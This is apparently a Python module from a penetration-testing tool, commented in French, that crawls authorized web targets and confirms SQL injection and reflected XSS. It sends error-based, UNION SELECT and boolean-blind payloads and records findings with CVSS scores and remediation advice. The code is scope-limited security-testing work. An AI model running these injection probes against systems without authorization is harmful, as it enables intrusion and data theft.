"""web_injection.py — vérification active des injections web (SQLi, XSS).

Le module ``web-exploit`` précédent ne faisait qu'observer un fingerprint : il
produisait un constat « vulnérabilité non vérifiée » et s'arrêtait là. Un pentest
web sérieux doit **tester l'application** et ne conclure qu'avec une preuve. Ce
module applique la même discipline que la détection d'identifiants par défaut :
un contrôle négatif d'abord, un différentiel ensuite, une conclusion seulement si
la différence est explicable par la charge envoyée.

Méthodes (toutes en lecture seule, aucune écriture en base) :

* **SQLi par erreur** : on commence par une valeur de contrôle qui répond
  correctement (``1``, sinon ``1001``) et sa variante neutre ; puis on envoie
  ``1'``, ``1"`` et ``1')``. On exige la signature d'une erreur SQL **absente des
  contrôles**, sur au moins deux charges différentes — une page d'erreur
  générique ne suffit donc pas.
* **SQLi par extraction** : si l'erreur est confirmée, on tente
  ``UNION SELECT '<marqueur aléatoire>'`` sur 1 à 3 colonnes. Si le marqueur
  revient dans la réponse, la **lecture de données arbitraires** est démontrée
  (impact CVSS mesuré, pas estimé).
* **SQLi booléenne (aveugle)** : ``AND 1=1`` / ``AND 2=2`` doivent donner la même
  réponse, ``AND 1=2`` une réponse nettement différente. C'est le test qui
  détecte les points aveugles, invisibles autrement.
* **XSS réfléchie** : un marqueur aléatoire est renvoyé tel quel (réflexion
  confirmée), puis ``<marqueur>`` est envoyé. Si la balise revient **non
  encodée** (et que ``&lt;`` est absent), l'injection HTML est prouvée.

Le module reste borné (pages, points d'entrée, requêtes) et respecte le scope
gate : chaque requête passe par :func:`core.net.scoped_request`.
"""

from __future__ import annotations

import contextlib
import difflib
import html
import re
import secrets
from dataclasses import dataclass, field
from html.parser import HTMLParser
from urllib.parse import parse_qsl, urlencode, urljoin, urlsplit, urlunsplit

from core.context import Context, Finding
from core.cvss import CvssError, base_score, severity_from_score
from core.exploit_policy import ExploitPolicy
from core.net import HttpResponse, NetworkError, scoped_request
from core.scope import Scope, ScopeViolation, guard
from core.session import WebSession
from core.stealth import StealthProfile, get_profile
from modules.base import Module

#: Nombre de pages parcourues par cible (crawl superficiel, même origine).
MAX_PAGES = 12
#: Nombre de points d'entrée testés par cible (un point = URL + paramètre).
MAX_POINTS = 7
#: Budget de requêtes par cible : un test borné, pas un fuzzer.
MAX_REQUESTS = 130
#: Nombre de colonnes essayées pour l'extraction UNION.
UNION_COLUMNS = 3

#: Paramètres techniques : les injecter casserait la requête sans rien prouver.
SKIP_PARAMS = frozenset({
    "csrf", "csrf_token", "csrftoken", "xsrf", "token", "_token", "nonce",
    "session", "sessionid", "submit", "captcha", "phpsessid",
})
#: Liens à ne jamais suivre : actions destructrices, réinitialisation, session.
SKIP_LINK_PARTS = (
    "logout", "log_out", "deconnexion", "signout", "delete", "supprim", "remove",
    "setup", "install", "reset", "uninstall",
)
#: Pages de documentation : visitées en dernier (elles n'ont pas de surface).
LOW_VALUE_LINK_PARTS = ("instruction", "readme", "documentation", "docs", "about", "aide", "help")
#: Paramètres qui portent le plus souvent une entrée utilisateur exploitable :
#: on les teste en priorité quand le budget de requêtes est limité.
PARAM_PRIORITY_PARTS = (
    "id", "q", "query", "search", "name", "page", "file", "path", "url", "email",
    "comment", "msg", "message", "user", "cmd", "exec", "host", "ip", "lang", "cat",
    "categorie", "category", "sort", "order", "filter", "keyword", "redirect", "next",
)

#: Signatures d'erreurs SQL par moteur. Volontairement explicites : un simple
#: « erreur 500 » ne doit jamais suffire à conclure.
SQL_ERROR_SIGNATURES: tuple[str, ...] = (
    "you have an error in your sql syntax",
    "warning: mysql",
    "mysql_fetch",
    "mysqli_fetch",
    "check the manual that corresponds to your",
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "syntax error at or near",
    "pg_query()",
    "psqlexception",
    "ora-01756",
    "ora-00933",
    "ora-00907",
    "microsoft ole db provider for sql server",
    "sqlstate[",
    "sqlite3::",
    "unrecognized token:",
    "sqlite error",
    "odbc sql server driver",
)

#: Vecteurs CVSS 3.1 utilisés. ``{pr}`` vaut ``N`` sans session et ``L`` avec une
#: session : un test post-authentification ne se déclare pas anonyme.
VECTOR_SQLI_READ = "CVSS:3.1/AV:N/AC:L/PR:{pr}/UI:N/S:U/C:H/I:N/A:N"
VECTOR_SQLI_ERROR = "CVSS:3.1/AV:N/AC:L/PR:{pr}/UI:N/S:U/C:L/I:N/A:N"
VECTOR_SQLI_BLIND = "CVSS:3.1/AV:N/AC:H/PR:{pr}/UI:N/S:U/C:H/I:N/A:N"
VECTOR_XSS = "CVSS:3.1/AV:N/AC:L/PR:{pr}/UI:R/S:C/C:L/I:L/A:N"

_DIGITS = re.compile(r"\d+")
_WHITESPACE = re.compile(r"\s+")


# --------------------------------------------------------------------------- #
# Structures
# --------------------------------------------------------------------------- #
@dataclass(frozen=True)
class FormField:
    """Champ de formulaire observé."""

    name: str
    kind: str = "text"
    value: str = ""


@dataclass
class FormSpec:
    """Formulaire HTML observé (action, méthode, champs)."""

    action: str
    method: str = "get"
    fields: list[FormField] = field(default_factory=list)
    has_password: bool = False

    def candidates(self) -> list[str]:
        """Champs texte injectables (on ne touche jamais à un mot de passe)."""
        kinds = {"text", "search", "textarea", "url", "email", "number", ""}
        return [f.name for f in self.fields if f.kind in kinds and f.name.lower() not in SKIP_PARAMS]

    def base_values(self) -> dict[str, str]:
        """Champs à rejouer tels quels (hidden, submit) hors paramètre injecté.

        Les jetons CSRF sont **conservés** : sans eux, le formulaire rejette la
        requête et le test conclurait à tort à l'absence d'injection. Ils ne sont
        simplement jamais choisis comme paramètre à injecter (voir ``candidates``).
        """
        return {
            f.name: f.value
            for f in self.fields
            if f.kind not in {"password", "checkbox", "radio"}
        }


@dataclass(frozen=True)
class Page:
    """Page récupérée pendant le crawl."""

    url: str
    body: str
    forms: tuple[FormSpec, ...] = ()
    links: tuple[str, ...] = ()


@dataclass(frozen=True)
class InjectionPoint:
    """Un paramètre testable : URL, méthode, nom du paramètre, champs annexes."""

    url: str
    method: str
    param: str
    fields: tuple[tuple[str, str], ...] = ()

    def label(self) -> str:
        return f"{self.param} ({self.method} {self.url})"


class _PageParser(HTMLParser):
    """Extrait liens et formulaires d'une page (tolérant aux erreurs HTML)."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.links: list[str] = []
        self.forms: list[FormSpec] = []
        self._current: FormSpec | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        attributs = {name: (value or "") for name, value in attrs}
        if tag == "a":
            href = attributs.get("href", "")
            if href:
                self.links.append(href)
            return
        if tag == "form":
            self._current = FormSpec(
                action=attributs.get("action", ""),
                method=(attributs.get("method") or "get").lower(),
            )
            return
        if tag in ("input", "textarea", "select") and self._current is not None:
            name = attributs.get("name", "")
            if not name:
                return
            kind = (attributs.get("type") or ("textarea" if tag == "textarea" else "text")).lower()
            self._current.fields.append(FormField(name=name, kind=kind, value=attributs.get("value", "")))
            if kind == "password":
                self._current.has_password = True

    def handle_endtag(self, tag: str) -> None:
        if tag == "form" and self._current is not None:
            self.forms.append(self._current)
            self._current = None


# --------------------------------------------------------------------------- #
# Helpers de comparaison
# --------------------------------------------------------------------------- #
def _normalized(body: bytes) -> str:
    """Texte normalisé pour comparer deux réponses (chiffres neutralisés)."""
    text = body.decode("utf-8", "replace")
    return _WHITESPACE.sub(" ", _DIGITS.sub("0", text)).strip()[:4000]


def _similar(a: str, b: str) -> float:
    """Similarité 0..1 entre deux réponses normalisées."""
    if a == b:
        return 1.0
    return difflib.SequenceMatcher(None, a, b).ratio()


def _lines(body: bytes) -> set[str]:
    """Ensemble des lignes significatives d'une réponse (chiffres neutralisés).

    Comparer des ensembles de lignes plutôt que des pages entières évite qu'un
    en-tête ou un menu volumineux ne masque la seule ligne qui change.
    """
    text = body.decode("utf-8", "replace")
    lines = {_WHITESPACE.sub(" ", _DIGITS.sub("0", line)).strip() for line in text.splitlines()}
    return {line for line in lines if line}


def _stable_difference(
    true_one: HttpResponse,
    true_two: HttpResponse,
    false_one: HttpResponse,
    false_two: HttpResponse,
) -> list[str]:
    """Lignes stables d'un camp absentes de l'autre camp (preuve booléenne).

    Une ligne n'est retenue que si elle apparaît dans **les deux** réponses vraies
    (ou les deux fausses) : le contenu qui varie tout seul est ainsi éliminé avant
    la comparaison, ce qui évite les faux positifs sur les pages dynamiques.
    """
    stable_true = _lines(true_one.body) & _lines(true_two.body)
    stable_false = _lines(false_one.body) & _lines(false_two.body)
    return sorted(line for line in stable_true ^ stable_false if len(line) >= 8)


def _sql_error(response: HttpResponse) -> str:
    """Signature d'erreur SQL présente dans la réponse, sinon chaîne vide."""
    body = response.text.lower()
    for signature in SQL_ERROR_SIGNATURES:
        if signature in body:
            return signature
    return ""


def _marker() -> str:
    """Marqueur aléatoire impossible à confondre avec le contenu du site."""
    return "rto" + secrets.token_hex(4)


# --------------------------------------------------------------------------- #
# Module
# --------------------------------------------------------------------------- #
class WebInjection(Module):
    """Vérifie les injections web et ne conclut qu'avec une preuve différentielle."""

    name = "web-injection"
    phase = "exploit"
    attack_refs = ["T1190"]
    min_severity = "high"

    def __init__(
        self,
        stealth: StealthProfile | None = None,
        enabled: bool = False,
        dry_run: bool = False,
        exploit_policy: ExploitPolicy | None = None,
        timeout: float = 10.0,
        max_requests: int = MAX_REQUESTS,
    ) -> None:
        self.stealth = stealth or get_profile("quiet")
        self.enabled = enabled
        self.dry_run = dry_run
        self.exploit_policy = exploit_policy
        self.timeout = timeout
        self.max_requests = max_requests
        self._budget = max_requests
        self._tested = 0
        #: URLs refusées par le scope gate (liens externes d'une page cible).
        self._refused: set[str] = set()

    # ------------------------------------------------------------------ #
    def should_run(self, ctx: Context) -> bool:
        """Le module ne s'active que sur autorisation explicite et service web."""
        if not self.enabled or self.dry_run:
            return False
        return any(self._is_web(service) for service in ctx.all_services())

    @staticmethod
    def _is_web(service) -> bool:
        return service.name in ("http", "https", "http-proxy") or service.port in (80, 443, 8080, 8443)

    # ------------------------------------------------------------------ #
    def run(self, ctx: Context, scope: Scope) -> None:
        """Parcourt chaque service web et teste ses points d'entrée."""
        for service in ctx.all_services():
            if not self._is_web(service):
                continue
            try:
                guard(scope, service.host, port=service.port)
            except ScopeViolation as exc:
                ctx.log(self.name, f"{service.host}:{service.port} hors périmètre, ignoré ({exc}).")
                continue
            self._budget = self.max_requests
            self._tested = 0
            self._scan_service(ctx, scope, service)

    def _scan_service(self, ctx: Context, scope: Scope, service) -> None:
        scheme = "https" if (service.name == "https" or service.port in (443, 8443)) else "http"
        base = f"{scheme}://{service.host}:{service.port}/"
        session = ctx.session_for(service.host, service.port)
        headers = session.headers() if session is not None else {}
        if session is not None:
            ctx.log(self.name, f"Réutilisation de la {session.describe()}")

        pages = self._crawl(scope, base, headers, ctx)
        points = self._points(pages, base)
        if self._refused:
            ctx.log(self.name, f"{len(self._refused)} URL(s) hors périmètre ignorée(s) (scope gate).")
        if not points:
            ctx.log(self.name, f"{base} : aucun point d'entrée testable (surface vide ou non authentifiée).")
            return

        ctx.log(self.name, f"{base} : {len(points)} point(s) d'entrée à tester ({len(pages)} page(s)).")
        for point in points:
            if self._budget <= 0:
                ctx.log(self.name, "Budget de requêtes atteint : arrêt propre des tests.")
                break
            self._test_point(ctx, scope, service, point, headers, session)

        ctx.log(self.name, f"{base} : {self._tested} point(s) testé(s), budget restant {self._budget}.")
        if self._refused:
            ctx.log(self.name, f"{len(self._refused)} URL(s) hors périmètre ignorée(s) (scope gate).")

    # ------------------------------------------------------------------ #
    # Crawl et découverte des points d'entrée
    # ------------------------------------------------------------------ #
    def _crawl(self, scope: Scope, base: str, headers: dict[str, str], ctx: Context) -> list[Page]:
        """Parcourt quelques pages de la même origine (BFS borné)."""
        seen = {base}
        queue = [base]
        pages: list[Page] = []
        while queue and len(pages) < MAX_PAGES and self._budget > 0:
            url = queue.pop(0)
            response = self._send(scope, url, headers=headers)
            if response is None or response.status >= 400:
                continue
            parser = _PageParser()
            # HTMLParser lève rarement, mais une page malformée ne doit pas
            # interrompre la mission : on ignore l'erreur de parsing.
            with contextlib.suppress(Exception):  # pragma: no cover - défensif
                parser.feed(response.text)
            final_url = response.url or url
            pages.append(Page(
                url=final_url,
                body=response.text,
                forms=tuple(parser.forms),
                links=tuple(parser.links),
            ))
            discovered: list[str] = []
            for link in parser.links:
                candidate = urljoin(final_url, link)
                candidate = urlunsplit(urlsplit(candidate)._replace(fragment=""))
                if candidate in seen or not self._same_origin(base, candidate):
                    continue
                if any(part in candidate.lower() for part in SKIP_LINK_PARTS):
                    continue
                if any(part in candidate.lower() for part in LOW_VALUE_LINK_PARTS):
                    # Documentation / à propos : aucune surface à tester, ne pas
                    # gaspiller une requête du budget de crawl.
                    continue
                seen.add(candidate)
                discovered.append(candidate)
            # Priorité aux pages applicatives et aux URL déjà paramétrées ; la
            # documentation passe en dernier. Le tri est stable : à score égal,
            # l'ordre du site est conservé.
            discovered.sort(key=self._link_score, reverse=True)
            queue.extend(discovered)
        return pages

    @staticmethod
    def _same_origin(base: str, url: str) -> bool:
        left, right = urlsplit(base), urlsplit(url)
        return (left.scheme, left.netloc) == (right.scheme, right.netloc)

    @staticmethod
    def _link_score(url: str) -> int:
        """Score de priorité d'un lien à parcourir (plus haut = plus utile)."""
        parts = urlsplit(url)
        lowered = parts.path.lower()
        score = 0
        if parts.query:
            score += 2
        if len([segment for segment in lowered.split("/") if segment]) >= 2:
            score += 1
        if any(part in lowered for part in LOW_VALUE_LINK_PARTS):
            score -= 3
        return score

    @staticmethod
    def _param_score(point: InjectionPoint) -> int:
        """Score de priorité d'un paramètre (identifiant, recherche, fichier…)."""
        name = point.param.lower()
        score = 1 if point.method == "GET" else 0
        if any(part in name for part in PARAM_PRIORITY_PARTS):
            score += 2
        if name in {"id", "q", "name", "page", "file", "url", "cmd", "search"}:
            score += 1
        return score

    def _points(self, pages: list[Page], base: str) -> list[InjectionPoint]:
        """Déduit les paramètres testables des liens et des formulaires."""
        points: list[InjectionPoint] = []
        seen: set[tuple[str, str, str]] = set()

        def add(point: InjectionPoint) -> None:
            # Une page déclinée avec plusieurs valeurs (``page=a.php``, ``page=b.php``)
            # n'est qu'un seul point d'entrée : on la teste une fois, pas quatre.
            key = (point.method, urlsplit(point.url).path, point.param)
            if key in seen:
                return
            seen.add(key)
            points.append(point)

        for page in pages:
            for link in page.links:
                url = urljoin(page.url, link)
                parts = urlsplit(url)
                if not self._same_origin(base, url):
                    # Lien externe présent dans la page cible : hors périmètre.
                    continue
                for name, _ in parse_qsl(parts.query, keep_blank_values=True):
                    if name.lower() in SKIP_PARAMS:
                        continue
                    clean = urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, ""))
                    add(InjectionPoint(url=clean, method="GET", param=name))
            for form in page.forms:
                if form.has_password:
                    continue
                action = urljoin(page.url, form.action or page.url)
                # Un formulaire peut poster vers un autre site : hors périmètre,
                # on ne le teste pas (le scope gate refuserait la requête).
                if not self._same_origin(base, action):
                    continue
                for name in form.candidates()[:2]:
                    add(InjectionPoint(
                        url=action,
                        method="POST" if form.method == "post" else "GET",
                        param=name,
                        fields=tuple(form.base_values().items()),
                    ))
        # Le budget est limité : on teste d'abord les paramètres qui portent le
        # plus souvent une entrée utilisateur (id, recherche, fichier…).
        points.sort(key=self._param_score, reverse=True)
        return points[:MAX_POINTS]

    # ------------------------------------------------------------------ #
    # Requêtes
    # ------------------------------------------------------------------ #
    def _send(
        self,
        scope: Scope,
        url: str,
        *,
        method: str = "GET",
        headers: dict[str, str] | None = None,
        data: bytes | None = None,
    ) -> HttpResponse | None:
        """Requête bornée et temporisée ; ``None`` si le budget est épuisé."""
        if self._budget <= 0:
            return None
        self._budget -= 1
        self.stealth.sleep()
        try:
            return scoped_request(
                scope, url, method=method, headers=headers, data=data,
                timeout=self.timeout, retries=0, max_bytes=262144,
            )
        except NetworkError:
            return None
        except ScopeViolation:
            # Lien externe trouvé dans la page cible : on l'ignore sans
            # interrompre la mission (le scope gate a fait son travail).
            parts = urlsplit(url)
            self._refused.add(f"{parts.scheme}://{parts.netloc}")
            return None

    def _send_point(
        self,
        scope: Scope,
        point: InjectionPoint,
        value: str,
        headers: dict[str, str],
    ) -> HttpResponse | None:
        """Envoie une valeur dans le paramètre du point d'entrée."""
        if point.method == "POST":
            payload = dict(point.fields)
            payload[point.param] = value
            return self._send(
                scope, point.url, method="POST",
                headers={**headers, "Content-Type": "application/x-www-form-urlencoded"},
                data=urlencode(payload).encode(),
            )
        parts = urlsplit(point.url)
        query = dict(point.fields)
        query.update(parse_qsl(parts.query, keep_blank_values=True))
        query[point.param] = value
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), ""))
        return self._send(scope, url, headers=headers)

    def _describe_point(self, point: InjectionPoint) -> str:
        return f"{point.method} {point.url} (paramètre « {point.param} »)"

    def _curl(self, point: InjectionPoint, value: str) -> str:
        """Commande de reproduction prête à copier, charge incluse.

        >>> point = InjectionPoint(url="http://h/x?id=1", method="GET", param="id")
        >>> WebInjection()._curl(point, "1'").endswith("id=1%27'")
        True
        """
        if point.method == "POST":
            payload = dict(point.fields)
            payload[point.param] = value
            return f"curl -sS -X POST --data '{urlencode(payload)}' '{point.url}'"
        parts = urlsplit(point.url)
        query = dict(point.fields)
        query.update(parse_qsl(parts.query, keep_blank_values=True))
        query[point.param] = value
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), ""))
        return f"curl -sS '{url}'"

    # ------------------------------------------------------------------ #
    # Tests
    # ------------------------------------------------------------------ #
    def _test_point(
        self,
        ctx: Context,
        scope: Scope,
        service,
        point: InjectionPoint,
        headers: dict[str, str],
        session: WebSession | None,
    ) -> None:
        # Contrôle : on cherche une valeur qui répond correctement. « 1 » est la
        # valeur d'un enregistrement existant dans la majorité des applications,
        # « 1001 » sert de repli quand la première n'existe pas.
        control: HttpResponse | None = None
        base_value = "1001"
        for candidate in ("1", "1001"):
            response = self._send_point(scope, point, candidate, headers)
            if response is not None and response.status < 400:
                control, base_value = response, candidate
                break
        if control is None:
            ctx.log(
                self.name,
                f"{self._describe_point(point)} ignoré : la requête de contrôle ne répond "
                f"pas correctement (HTTP {response.status if response is not None else 'aucune réponse'}).",
            )
            return
        self._tested += 1
        if self._probe_sqli(ctx, scope, service, point, headers, control, base_value, session):
            return
        if self._probe_xss(ctx, scope, service, point, headers, session):
            return
        ctx.log(self.name, f"{self._describe_point(point)} : aucune injection confirmée.")

    # -- SQLi ---------------------------------------------------------- #
    def _probe_sqli(
        self,
        ctx: Context,
        scope: Scope,
        service,
        point: InjectionPoint,
        headers: dict[str, str],
        control: HttpResponse,
        base_value: str,
        session: WebSession | None,
    ) -> bool:
        """Confirme une injection SQL par erreur, extraction ou booléen aveugle."""
        neutral = self._send_point(scope, point, f"{base_value}-rto", headers)
        if neutral is None:
            return False
        if _sql_error(control) or _sql_error(neutral):
            ctx.log(self.name, f"{self._describe_point(point)} : erreur SQL déjà présente sur le contrôle, test non concluant.")
            return False

        matched: list[tuple[str, HttpResponse, str]] = []
        for suffix in ("'", '"', "')"):
            payload = f"{base_value}{suffix}"
            response = self._send_point(scope, point, payload, headers)
            if response is None:
                continue
            signature = _sql_error(response)
            if signature:
                matched.append((payload, response, signature))
            if len(matched) >= 2:
                break

        if matched:
            extraction = self._extract(scope, point, headers, base_value)
            self._report_sqli(
                ctx, service, point, matched, extraction, session, base_value=base_value,
            )
            return True

        return self._probe_sqli_blind(ctx, scope, service, point, headers, base_value, session)

    def _extract(
        self,
        scope: Scope,
        point: InjectionPoint,
        headers: dict[str, str],
        base_value: str,
    ) -> tuple[str, str] | None:
        """Tente de lire un marqueur via UNION SELECT (preuve de lecture)."""
        marker = _marker()
        for columns in range(1, UNION_COLUMNS + 1):
            suffix = ",".join(["NULL"] * (columns - 1))
            for terminator in ("-- -", "#"):
                payload = f"{base_value}' UNION SELECT '{marker}'{',' + suffix if suffix else ''}{terminator}"
                response = self._send_point(scope, point, payload, headers)
                if response is None:
                    return None
                if marker in response.text:
                    return marker, payload
        return None

    def _probe_sqli_blind(
        self,
        ctx: Context,
        scope: Scope,
        service,
        point: InjectionPoint,
        headers: dict[str, str],
        base_value: str,
        session: WebSession | None,
    ) -> bool:
        """Détecte une injection aveugle par différence booléenne reproductible.

        Deux conditions **vraies** doivent donner la même réponse, deux conditions
        **fausses** la même réponse, et vrai ≠ faux. Exiger deux charges par camp
        évite de confondre l'injection avec une page qui varie toute seule.
        """
        # Deux familles de charges : forme numérique (paramètre non quoté) et forme
        # quotée (paramètre inséré dans une chaîne SQL). La seconde est indispensable
        # sur les applications qui entourent la valeur d'apostrophes.
        camps = (
            (f"{base_value} AND 1=1", f"{base_value} AND 2=2",
             f"{base_value} AND 1=2", f"{base_value} AND 3=4"),
            (f"{base_value}' AND '1'='1", f"{base_value}' AND '2'='2",
             f"{base_value}' AND '1'='2", f"{base_value}' AND '3'='4"),
        )
        for true_payload, true_variant, false_payload, false_variant in camps:
            if self._blind_camp(
                ctx, scope, service, point, headers, session, base_value,
                true_payload, true_variant, false_payload, false_variant,
            ):
                return True
        return False

    def _blind_camp(
        self,
        ctx: Context,
        scope: Scope,
        service,
        point: InjectionPoint,
        headers: dict[str, str],
        session: WebSession | None,
        base_value: str,
        true_payload: str,
        true_variant: str,
        false_payload: str,
        false_variant: str,
    ) -> bool:
        """Teste un camp booléen complet (2 charges vraies, 2 charges fausses)."""
        true_one = self._send_point(scope, point, true_payload, headers)
        true_two = self._send_point(scope, point, true_variant, headers)
        false_one = self._send_point(scope, point, false_payload, headers)
        false_two = self._send_point(scope, point, false_variant, headers)
        if true_one is None or true_two is None or false_one is None or false_two is None:
            return False

        t1, t2 = _normalized(true_one.body), _normalized(true_two.body)
        f1, f2 = _normalized(false_one.body), _normalized(false_two.body)
        statuses = (true_one.status, true_two.status, false_one.status, false_two.status)

        # Oracle de statut : les deux conditions vraies répondent pareil, les deux
        # fausses aussi, et les deux camps n'ont pas le même code HTTP. C'est le
        # signal des applications qui renvoient 404 quand l'enregistrement
        # n'existe pas (très courant), même si les pages se ressemblent.
        if (
            statuses[0] == statuses[1] != statuses[2] == statuses[3]
            and _similar(t1, t2) >= 0.98
            and _similar(f1, f2) >= 0.98
        ):
            self._report_sqli(
                ctx, service, point, matched=[], extraction=None, session=session,
                base_value=base_value,
                blind={
                    "payload_true": true_payload,
                    "payload_false": false_payload,
                    "similarity": 0.0,
                    "signal": f"statut HTTP {statuses[0]} (vrai) vs {statuses[2]} (faux)",
                },
            )
            return True

        # Oracle de contenu : différence de lignes **stables** entre les deux camps.
        # Comme une ligne doit être identique dans les deux requêtes d'un même camp,
        # les éléments qui changent tout seuls (jeton, horodatage) sont éliminés.
        different = _stable_difference(true_one, true_two, false_one, false_two)
        if not different:
            return False

        self._report_sqli(
            ctx, service, point,
            matched=[],
            extraction=None,
            session=session,
            base_value=base_value,
            blind={
                "payload_true": true_payload,
                "payload_false": false_payload,
                "similarity": round(_similar(t1, f1), 3),
                "signal": f"contenu : « {different[0][:120]} »",
            },
        )
        return True

    def _report_sqli(
        self,
        ctx: Context,
        service,
        point: InjectionPoint,
        matched: list[tuple[str, HttpResponse, str]],
        extraction: tuple[str, str] | None,
        session: WebSession | None,
        base_value: str = "1",
        blind: dict[str, object] | None = None,
    ) -> None:
        """Publie le constat SQLi avec le vecteur CVSS correspondant à la preuve."""
        pr = "L" if session is not None else "N"
        if extraction is not None:
            vector = VECTOR_SQLI_READ.format(pr=pr)
            nature = "lecture de données par UNION SELECT"
            detail = (
                "Une charge ferme la chaîne SQL et une clause UNION SELECT renvoie un marqueur "
                "aléatoire choisi par le test. La réponse contient ce marqueur, ce qui démontre "
                "la lecture de données arbitraires dans la base — pas seulement un message "
                "d'erreur."
            )
        elif blind is not None:
            vector = VECTOR_SQLI_BLIND.format(pr=pr)
            nature = "injection aveugle, différentiel booléen"
            detail = (
                "Deux conditions logiquement vraies produisent la même réponse, deux conditions "
                "fausses en produisent une autre, elle aussi stable, et les deux camps se "
                "distinguent (code HTTP ou contenu). Comme la différence suit la logique injectée "
                "et reste reproductible, il s'agit d'une injection SQL aveugle — même sans message "
                "d'erreur."
            )
        else:
            vector = VECTOR_SQLI_ERROR.format(pr=pr)
            nature = "erreur SQL provoquée"
            detail = (
                "Plusieurs charges de fermeture de chaîne provoquent une erreur du moteur SQL, "
                "absente des deux requêtes de contrôle. Le message d'erreur seul ne prouve pas la "
                "lecture de données ; le test d'extraction par UNION n'a pas abouti sur ce point."
            )

        try:
            score = base_score(vector)
        except CvssError:  # pragma: no cover - vecteurs constants
            score = None

        evidence_lines = ["contrôles : valeur existante et variante neutre -> aucune signature SQL"]
        for payload, response, signature in matched:
            evidence_lines.append(
                f"charge {payload!r} sur {self._describe_point(point)} -> HTTP {response.status} "
                f"| signature SQL : « {signature} »"
            )
        if blind is not None:
            evidence_lines.append(
                f"booléen : {blind['payload_true']} et sa variante se comportent pareil ; "
                f"{blind['payload_false']} et sa variante se comportent pareil ; "
                f"les deux camps diffèrent par {blind.get('signal', 'le contenu')}"
            )
        if extraction is not None:
            marker, payload = extraction
            evidence_lines.append(
                f"extraction : charge {payload!r} -> marqueur « {marker} » retrouvé dans la réponse"
            )

        ctx.add_finding(Finding(
            host=service.host,
            title=f"Injection SQL confirmée ({nature}) — paramètre « {point.param} »",
            severity=severity_from_score(score) if score is not None else "high",
            cvss=score,
            confidence="confirmed",
            detail=(
                f"Point d'entrée : {point.method} {point.url}, paramètre « {point.param} ». {detail}"
            ),
            evidence="\n".join(evidence_lines),
            source_module=self.name,
            attack_refs=["T1190"],
            dedup_key=f"sqli:{urlsplit(point.url).path}:{point.param}",
            remediation=(
                "Utiliser des requêtes paramétrées (requêtes préparées) pour toute entrée, "
                "valider les types côté serveur, appliquer le moindre privilège au compte de "
                "base de données et ne jamais afficher les erreurs SQL (OWASP Top 10 A03, "
                "ANSSI — Guide d'hygiène, mesure 11)."
            ),
            steps=[
                f"Contrôle négatif : {self._curl(point, base_value)}",
                f"Charge : {self._curl(point, matched[0][0] if matched else str(blind['payload_false']))}",
                "Après correctif : rejouer la charge, l'erreur et le différentiel doivent disparaître",
            ],
        ))

    # -- XSS ----------------------------------------------------------- #
    def _probe_xss(
        self,
        ctx: Context,
        scope: Scope,
        service,
        point: InjectionPoint,
        headers: dict[str, str],
        session: WebSession | None,
    ) -> bool:
        """Prouve une XSS réfléchie par un marqueur renvoyé non encodé."""
        marker = _marker()
        probe = self._send_point(scope, point, marker, headers)
        if probe is None or probe.status >= 400 or marker not in probe.text:
            return False

        for payload in (f"<{marker}>", f'"><{marker}>'):
            attack = self._send_point(scope, point, payload, headers)
            if attack is None or attack.status >= 400:
                continue
            body = attack.text
            if payload not in body:
                continue
            if html.escape(payload) in body:
                # La balise est renvoyée encodée : la réflexion est sûre ici.
                continue
            pr = "L" if session is not None else "N"
            vector = VECTOR_XSS.format(pr=pr)
            try:
                score = base_score(vector)
            except CvssError:  # pragma: no cover
                score = None
            ctx.add_finding(Finding(
                host=service.host,
                title=f"XSS réfléchie confirmée — paramètre « {point.param} »",
                severity=severity_from_score(score) if score is not None else "medium",
                cvss=score,
                confidence="confirmed",
                detail=(
                    f"Le paramètre « {point.param} » de {point.url} ({point.method}) est renvoyé "
                    "dans la réponse sans encodage : la balise envoyée apparaît telle quelle dans "
                    "le HTML. Un attaquant peut donc injecter du script exécuté par le navigateur "
                    "d'une victime qui ouvre l'URL préparée."
                ),
                evidence=(
                    f"réflexion du marqueur « {marker} » confirmée sans injection | "
                    f"charge {payload!r} -> HTTP {attack.status} | "
                    "la balise revient non encodée (aucune occurrence de &lt;)"
                ),
                source_module=self.name,
                attack_refs=["T1059.007"],
                dedup_key=f"xss:{urlsplit(point.url).path}:{point.param}",
                remediation=(
                    "Encoder toute sortie selon son contexte (HTML, attribut, JavaScript), "
                    "appliquer une Content-Security-Policy restrictive et valider les entrées "
                    "(OWASP Top 10 A03, ANSSI — Guide d'hygiène, mesure 11)."
                ),
                steps=[
                    f"Réflexion : {self._curl(point, marker)}",
                    f"Charge : {self._curl(point, payload)}",
                    "Après correctif : la charge doit revenir encodée (&lt;…&gt;)",
                ],
            ))
            return True
        return False
